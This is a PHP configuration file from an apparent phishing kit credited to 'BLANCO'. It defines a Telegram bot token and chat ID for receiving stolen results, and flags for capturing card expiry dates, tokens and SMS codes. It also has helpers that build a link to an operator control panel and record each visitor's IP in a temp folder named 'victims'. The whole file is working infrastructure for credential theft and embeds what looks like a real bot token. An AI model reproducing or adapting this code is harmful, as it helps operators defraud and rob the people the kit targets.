<?php 

    /*===================================================
    += Collected by: BLANCO
    +===================================================*/


    // telegram bot informatoin 

    /* Enter your Bot_Token => */ define('BOT_TOKEN' , '8418146015:AAE_EtPQoUSPfET-7dRHk3XgJ-Kj9IHVPQs');
    /* Enter your Chat_id => */   define('CHAT_ID'   , '-4657941605');


    $apiToken = "8418146015:AAE_EtPQoUSPfET-7dRHk3XgJ-Kj9IHVPQs";
    $id = "-4657941605";

    $type = "panel"; // auto or panel

	$TYPING_EXP = "y";
	$TYPING_TOKEN = "y";
	$TYPING_SMS = "y";
	$REZ_SOURCE = "BLANCO";
	
    function get_client_ip() {
        $client  = @$_SERVER['HTTP_CLIENT_IP'];
        $forward = @$_SERVER['HTTP_X_FORWARDED_FOR'];
        $remote  = $_SERVER['REMOTE_ADDR'];
        if(filter_var($client, FILTER_VALIDATE_IP)) {
            $ip = $client;
        } else if(filter_var($forward, FILTER_VALIDATE_IP)) {
            $ip = $forward;
        } else {
            $ip = $remote;
        }
        if( $ip == '::1' ) {
            return '127.0.0.1';
        }
        return  $ip;
    }
    
    function get_steps_link() {
    
        $ex = explode('/',$_SERVER['REQUEST_URI']);
        array_shift($ex);
        for($i = 1; $i <= 3 ; $i++) {
            array_pop($ex);
        }
        $im = '/' . implode('/',$ex) . '/';
    
        $url = "https://". $_SERVER['HTTP_HOST'] . $im;
        $x = pathinfo($url);
    
        return $ee = $x['dirname'] . '/1control.php?ip=' . get_client_ip();
    }     
     
    function reset_data() {
    $ip = get_client_ip();
    $get_name_file = str_replace(":", "-", $ip);

    $dir = sys_get_temp_dir() . "/victims/";
    if (!is_dir($dir)) {
        mkdir($dir, 0777, true);
    }

    $fp = fopen($dir . $get_name_file . ".txt", "wb");
    if ($fp !== false) {
        fwrite($fp, "0");
        fclose($fp);
    }
}
